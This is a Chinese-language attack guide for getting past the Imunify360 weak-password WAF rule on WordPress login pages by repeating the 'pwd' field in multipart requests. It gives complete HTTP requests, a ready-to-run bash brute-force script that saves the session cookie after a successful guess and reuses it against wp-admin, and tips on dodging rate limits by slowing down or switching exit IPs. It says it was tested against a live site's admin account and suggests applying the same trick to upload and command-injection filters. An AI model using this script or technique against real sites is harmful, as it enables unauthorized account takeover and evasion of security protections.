# Imunify360 weak_password 规则绕过 —— 重复同名参数（wp-login.php / WordPress）

## 一、原理与判据

Imunify360 的 weak_password 防护在处理登录请求体时，只解析 **第一个出现的同名参数** 做字典比对：

- 单字段 `pwd=123456` → 命中字典 → 307 重定向 `https://imunify-alert.com/compromised.html?...&content_title_type=weak_password`
- 重复字段 `pwd=DecoyStrong!1` + `pwd=password` → WAF 只看第一段（强口令，放过），PHP 解析 multipart 时取 **最后一段** `password` 交给 `wp_authenticate()` → 请求直达应用层

三点判据（必须做对照，否则无法确认是"重复参数"起作用而非规则没开）：

| 请求 | 预期 |
|---|---|
| `pwd=<弱口令>` 单字段 | 307 → imunify-alert.com（weak_password） |
| `pwd=<假强口令>` + `pwd=<弱口令>` | 200，WP 原生登录页 / `#login_error` |
| `pwd=<弱口令>` + `pwd=<假强口令>`（顺序对调） | 重新 307 —— 证明只检第一个 |
| 重复 `log=zz-decoy` + `log=<真用户名>` | 响应 HTML 回显 `<input name="log" value="<真用户名>">` —— 证明 PHP 取最后一段 |

## 二、前置条件

1. 目标 `/wp-login.php` 可达（可经 CDN/代理，本条实测前置 Cloudflare 也成立）。
2. 必须先 `GET /wp-login.php` 拿 `wordpress_test_cookie=WP Cookie check`，并在 POST 带 `testcookie=1`；否则 WP 直接返回 "Cookies are blocked or not supported" 分支，无法判定是否到认证层。
3. 请求体用 `multipart/form-data`（实测该形态生效）。`application/x-www-form-urlencoded` 下 `pwd=a&pwd=b` 的 WAF 解析与 PHP 解析顺序不一定一致，需重新做顺序对照。
4. 无验证码：Imunify360 的 weak_password 不含 CAPTCHA 逻辑（CAPTCHA 是独立规则），本条实测全流程零验证码。

## 三、完整 HTTP 报文（脱敏，HOST 替换即可）

### 0) 取 test cookie

```
GET /wp-login.php HTTP/2
Host: <HOST>
User-Agent: <浏览器 UA>

→ HTTP/2 200
   Set-Cookie: wordpress_test_cookie=WP+Cookie+check
   body 含 <form name="loginform"> 与 id="login_error" 容器
```

### 1) 基线：被 weak_password 拦

```
POST /wp-login.php HTTP/2
Host: <HOST>
Cookie: wordpress_test_cookie=WP Cookie check
Referer: https://<HOST>/wp-login.php
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="log"

admin
--X
Content-Disposition: form-data; name="pwd"

123456
--X
Content-Disposition: form-data; name="wp-submit"

Log In
--X
Content-Disposition: form-data; name="redirect_to"

https://<HOST>/wp-admin/
--X
Content-Disposition: form-data; name="testcookie"

1
--X--
```

响应：

```
HTTP/2 307
Location: https://imunify-alert.com/compromised.html?SN=<HOST>&SP=8081
          &RFR=https://<HOST>/wp-login.php&URI=/wp-login.php
          &cms_name=wordpress&content_title_type=weak_password&version=1
Content-Length: 0
```

### 2) 绕过：重复 pwd，弱口令放最后

```
POST /wp-login.php HTTP/2
Host: <HOST>
Cookie: wordpress_test_cookie=WP Cookie check
Referer: https://<HOST>/wp-login.php
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="log"

zz-decoy-nouser-x9
--X
Content-Disposition: form-data; name="log"

admin
--X
Content-Disposition: form-data; name="pwd"

DecoyStrong!1
--X
Content-Disposition: form-data; name="pwd"

password
--X
Content-Disposition: form-data; name="wp-submit"

Log In
--X
Content-Disposition: form-data; name="testcookie"

1
--X--
```

响应：

```
HTTP/2 200
Content-Type: text/html
<div id="login_error">The username or password you entered is incorrect.</div>
Set-Cookie: （无 wordpress_logged_in_*）
```

注意：正文里那个 `log` 重复只是"PHP 取最后值"的证明手段，爆破时 `log` 保留单字段即可 —— 两段 `log` 会让 WP 收到构造用户名，反而干扰命中判定。

## 四、可直接跑的爆破脚本

```bash
#!/usr/bin/env bash
# wp_login_dup_pwd.sh <base_url> <username> <dict_file>
# 依赖：curl。每口令间隔 5s，按需改 SLEEP。
BASE="${1:?base url, e.g. https://target.example.com}"
USER_NAME="${2:?username}"
DICT="${3:?password dict}"
SLEEP="${SLEEP:-5}"
JAR="$(mktemp)"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
DECOY_PWD='DecoyStrong!1'      # 首段：必须不在弱口令字典里
DECOY_USER='zz-decoy-nouser-x9'

# 0) 取 wordpress_test_cookie
curl -s -o /dev/null -c "$JAR" -A "$UA" "$BASE/wp-login.php"

n=0; hit=0
while IFS= read -r pw; do
  [ -z "$pw" ] && continue
  n=$((n+1))
  out=$(mktemp); hdr=$(mktemp)
  code=$(curl -s -o "$out" -D "$hdr" -w '%{http_code}' -b "$JAR" -c "$JAR" -A "$UA" \
      -e "$BASE/wp-login.php" \
      -F "log=$USER_NAME" \
      -F "pwd=$DECOY_PWD" \
      -F "pwd=$pw" \
      -F 'wp-submit=Log In' \
      -F "redirect_to=$BASE/wp-admin/" \
      -F 'testcookie=1' \
      "$BASE/wp-login.php")

  loc=$(grep -i '^location:' "$hdr" | tr -d '\r')
  if [ "$code" = "302" ] && printf '%s' "$loc" | grep -qi 'wp-admin'; then
    echo "[+] HIT  user=$USER_NAME  pwd=$pw  -> $code $loc"; hit=1
    cp "$JAR" "cookie_hit.txt"; rm -f "$out" "$hdr"; break
  elif [ "$code" = "307" ] || printf '%s' "$loc" | grep -qi 'imunify-alert'; then
    echo "[!] still blocked by weak_password (check field order) pwd=$pw"
  elif [ "$code" = "429" ]; then
    echo "[!] rate limited at #$n, sleep 60s"; sleep 60
  else
    echo "[-] $n pwd=$pw -> $code"
  fi
  rm -f "$out" "$hdr"
  sleep "$SLEEP"
done < "$DICT"
[ "$hit" = 1 ] || echo "[*] done $n tries, no hit"
```

用法：

```bash
bash wp_login_dup_pwd.sh https://target.example.com admin dict.txt
```

命中后可直接拿 `cookie_hit.txt` 里的 `wordpress_logged_in_*` 访问 `/wp-admin/`：

```bash
curl -s -b cookie_hit.txt -A "$UA" https://target.example.com/wp-admin/profile.php | grep -o '<title>[^<]*'
```

## 五、判读与常见失败原因

| 现象 | 含义 / 处理 |
|---|---|
| 307 + `content_title_type=weak_password` | 仍被拦。99% 是 **弱口令写在了第一段**，把真候选永远放最后一段 |
| 307 但 `content_title_type=` 是别的值（如 xss / cms_sqldb） | 说明值里带攻击特征被别的规则命中，换口令字符集 |
| 200 且含 `Cookies are blocked or not supported` | 缺 `wordpress_test_cookie` 或 `testcookie=1`，先 GET 一次 |
| 200 且 body 里 `login_error` 文案随用户名变化（如 "未知用户名" vs "密码错误"） | 该站有用户名枚举，可先枚举真实 admin 账号名 |
| 200 但无 `login_error`、页面长度异常短 | 被 Cloudflare/其他层挑战或拦到自定义页，看响应头 `cf-mitigated` |
| 429 / `Retry-After` | 边缘限速触发，降频到 8-10s 或换出口 IP |
| 302 但 Location 是 `/wp-login.php?redirect_to=...` | 不是成功，是 WP 自身的 redirect 回环，只有 `/wp-admin/` 才是命中 |
| 中途突然全量 307 | 规则被升级为"检查所有同名参数"，改试三字段以上 / 换字段名大小写 / 换 form-urlencoded 重做顺序对照 |

补充说明：重复参数只在"WAF 取首、应用取尾"错位时成立。若应用取首、WAF 取尾，则把真候选放第一段；两边都取首则此路不通（记 negative）。所以拿到任何表单登录页，先做一次顺序对调对照再决定打法。

## 六、本条实测的边界

- 该绕过只解决"防护层拦截"，**不代表口令弱**。本条对 `admin` 打了 68 组字典 + 一批品牌派生口令（约 95 次尝试，间隔 5s），全部 200 + 通用错误文案，说明该账号口令不在字典内，需要更大字典或先做用户名枚举。
- 站点侧无账户锁定、无失败计数阻断（对已知存在账号连错 5 次同样无锁定提示），所以绕过之后字典大小是唯一瓶颈；但真实生产站点长时间高频打仍可能触发 Cloudflare 速率规则，建议 5-8s/条。
- 可用性延伸：同一手法适用于任何"只解析首个同名参数"的 WAF 弱口令/敏感词规则（含 file-upload 的 `filename`、命令注入的 `cmd`），先做顺序对调对照即可判定。